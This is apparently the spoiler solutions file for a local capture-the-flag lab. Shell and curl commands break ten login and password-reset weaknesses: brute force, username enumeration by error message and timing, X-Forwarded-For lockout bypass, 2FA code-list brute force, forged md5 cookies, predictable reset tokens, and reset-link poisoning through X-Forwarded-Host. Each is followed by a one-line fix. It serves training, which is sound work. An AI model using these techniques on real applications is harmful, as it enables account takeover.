# Solutions · Authentication and sessions (The Ferryman)

Spoilers. Flags are random for every new container, so this file shows how each door is
opened. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8220` · Exploit server: `http://localhost:8221`

Run the first block from the repository root: it remembers where the word list is. `door DOOR
USER PASSWORD` signs in and prints what is behind the door.

```bash
B=http://127.0.0.1:8220
L=$PWD/labs/authentication/wordlists/passwords.txt
J=$(mktemp)
door() { curl -s -c "$J" -o /dev/null "$B/door/$1/login" -d "username=$2&password=$3"; curl -s -b "$J" "$B/door/$1/inside" | grep -o 'FLAG{[^}]*}'; }
```

| # | Door | Account | Weakness |
|---|------|---------|----------|
| 1 | Wi-Fi controller | `installer` | factory password in the quick start guide |
| 2 | Staff rota | `gideon` | the error names existing users; password `thunder` |
| 3 | Housekeeping | `marisol` | existing users answer slower; password `ginger` |
| 4 | Wine cellar | `sommelier` | lock-out by `X-Forwarded-For`; password `matrix` |
| 5 | Front desk | `porter` | the session is valid before the code |
| 6 | Safe room | `duty-manager` | the code form accepts a list, with no limit |
| 7 | Members' lounge | `commodore` | cookie = `base64(name).md5(name:joined)` |
| 8 | Bookings desk | `reservations` | reset token = `md5(username + time)` |
| 9 | Payroll | `bursar` | reset link built from `X-Forwarded-Host` |
| 10 | Manager's office | `leonora.vance` | the last reset step trusts the `username` field |

Signing in gives a cookie `fm_<door>`. The flag is on `/door/<door>/inside`.

---

## 1 · Wi-Fi controller

`/door/wifi/manual`: user `installer`, password `halyard-setup`.

```bash
door wifi installer halyard-setup
```

## 2 · Staff rota

A name that does not exist gets "There is no rota account called…", one that does gets "That is
not the password of…". Of the first names on `/team`, five exist: gideon, ines, cormac, petra,
hamish.

```bash
for p in $(cat "$L"); do curl -s -o /dev/null -w "%{http_code} $p\n" $B/door/rota/login -d "username=gideon&password=$p"; done | grep -v '^401'
```

The only answer that is not a 401 is the one for `thunder`:

```bash
door rota gideon thunder
```

## 3 · Housekeeping

The message never changes, the time does: an account that exists has its password checked
against a bcrypt hash.

```bash
for u in leonora gideon marisol tobias ines cormac wilhelmina ansel petra hamish delphine barnaby; do
  printf '%-12s %s\n' $u "$(curl -s -o /dev/null -w '%{time_total}' $B/door/housekeeping/login -d "username=$u&password=x")"
done
```

marisol, ines and delphine are ten times slower. Then the list against each: `marisol` /
`ginger`.

```bash
door housekeeping marisol ginger
```

## 4 · Wine cellar

After three wrong passwords: "Three wrong passwords from 172.x.x.x. That address is locked out".
The address is the first value of `X-Forwarded-For` when the header is there.

```bash
n=0; for p in $(cat "$L"); do n=$((n+1))
  curl -s -o /dev/null -w "%{http_code} $p\n" -H "X-Forwarded-For: 10.0.0.$n" $B/door/cellar/login -d "username=sommelier&password=$p"
done | grep -v '^401'
```

Every guess came from another address, so nothing was locked, and the password is `matrix`:

```bash
door cellar sommelier matrix
```

## 5 · Front desk

```bash
curl -s -c "$J" -o /dev/null $B/door/frontdesk/login -d 'username=porter&password=midnight-oil'
curl -s -b "$J" $B/door/frontdesk/inside | grep -o 'FLAG{[^}]*}'
```

## 6 · Safe room

The code form has two fields called `code[]`. The server takes a list of any length and checks
whether the right code is in it.

```bash
curl -s -c "$J" -o /dev/null $B/door/safe/login -d 'username=duty-manager&password=anchor-chain'
python3 -c "import json;print(json.dumps({'code':['%04d'%n for n in range(10000)]}))" \
  | curl -s -b "$J" -o /dev/null -H 'Content-Type: application/json' -d @- $B/door/safe/code
curl -s -b "$J" $B/door/safe/inside | grep -o 'FLAG{[^}]*}'
```

Ten thousand single requests work too: nothing counts them.

## 7 · Members' lounge

Register, sign in with "keep me signed in" and read `lounge_stay`: `base64(username)`, a dot,
and `md5("username:YYYY-MM-DD")` with the day you joined. `/door/lounge/members` says the
commodore joined on 1998-06-01.

```bash
C="$(printf %s commodore | base64).$(printf %s 'commodore:1998-06-01' | openssl md5 -r | cut -d' ' -f1)"
curl -s -b "lounge_stay=$C" $B/door/lounge/inside | grep -o 'FLAG{[^}]*}'
```

## 8 · Bookings desk

Your own reset email (register, ask, read `/door/bookings/mail`) has a token that is
`md5(username + unix time)`.

```bash
D=$(curl -s -o /dev/null -D - $B/door/bookings/forgot -d 'username=reservations' | sed -n 's/^[Dd]ate: //p' | tr -d '\r')
S=$(python3 -c 'import sys, email.utils as e; print(int(e.parsedate_to_datetime(sys.argv[1]).timestamp()))' "$D")
for t in $(seq $((S-2)) $((S+2))); do
  k=$(printf %s "reservations$t" | openssl md5 -r | cut -d' ' -f1)
  [ "$(curl -s -o /dev/null -w '%{http_code}' "$B/door/bookings/reset?token=$k")" = 200 ] && T=$k
done
curl -s -o /dev/null $B/door/bookings/reset -d "token=$T&password=Sunday-2026"
door bookings reservations Sunday-2026
```

The second comes from the `Date` header of the answer, which is the server's own clock:
`date +%s` on your machine works as well while both clocks agree, and a container's clock can
be a few seconds off after the host has slept.

## 9 · Payroll

The token is random, but the link in the email is `http://<X-Forwarded-Host>/door/payroll/reset?token=…`,
and the mail gateway opens it.

```bash
curl -s -o /dev/null $B/door/payroll/forgot -d 'username=bursar' -H 'X-Forwarded-Host: localhost:8221'
T=$(curl -s http://localhost:8221/_/state.json | grep -o 'reset?token=[0-9a-f]*' | head -1 | cut -d= -f2)
curl -s -o /dev/null $B/door/payroll/reset -d "token=$T&password=Sunday-2026"
door payroll bursar Sunday-2026
```

The token is in the log of the exploit server, newest request first.

## 10 · Manager's office

The first step of the reset says whether a username exists: `leonora` does not,
`leonora.vance` (the first part of her email on `/team`) does. Register an account of your
own, with a question and an answer. Go through the reset as yourself: username, your answer,
and on the third step change the hidden `username` field.

```bash
U=me$RANDOM
curl -s -c "$J" -o /dev/null $B/door/office/register -d "username=$U&password=whatever1&question=pet&answer=biscuit"
curl -s -b "$J" -c "$J" -o /dev/null $B/door/office/forgot -d "username=$U"
curl -s -b "$J" -c "$J" -o /dev/null $B/door/office/question -d 'answer=biscuit'
curl -s -b "$J" -o /dev/null $B/door/office/newpass -d 'username=leonora.vance&password=Sunday-2026'
door office leonora.vance Sunday-2026
```

---

## The fix, in one line each

1: no factory account survives installation. 2 and 3: one message, and always compute the
hash. 4: count per account as well, and take the address from the connection. 5 and 6: the
session is valid only after every step, one code per request, a few attempts. 7: a random
value stored on the server. 8: random tokens. 9: build links from configuration. 10: the
server remembers whose reset it is.
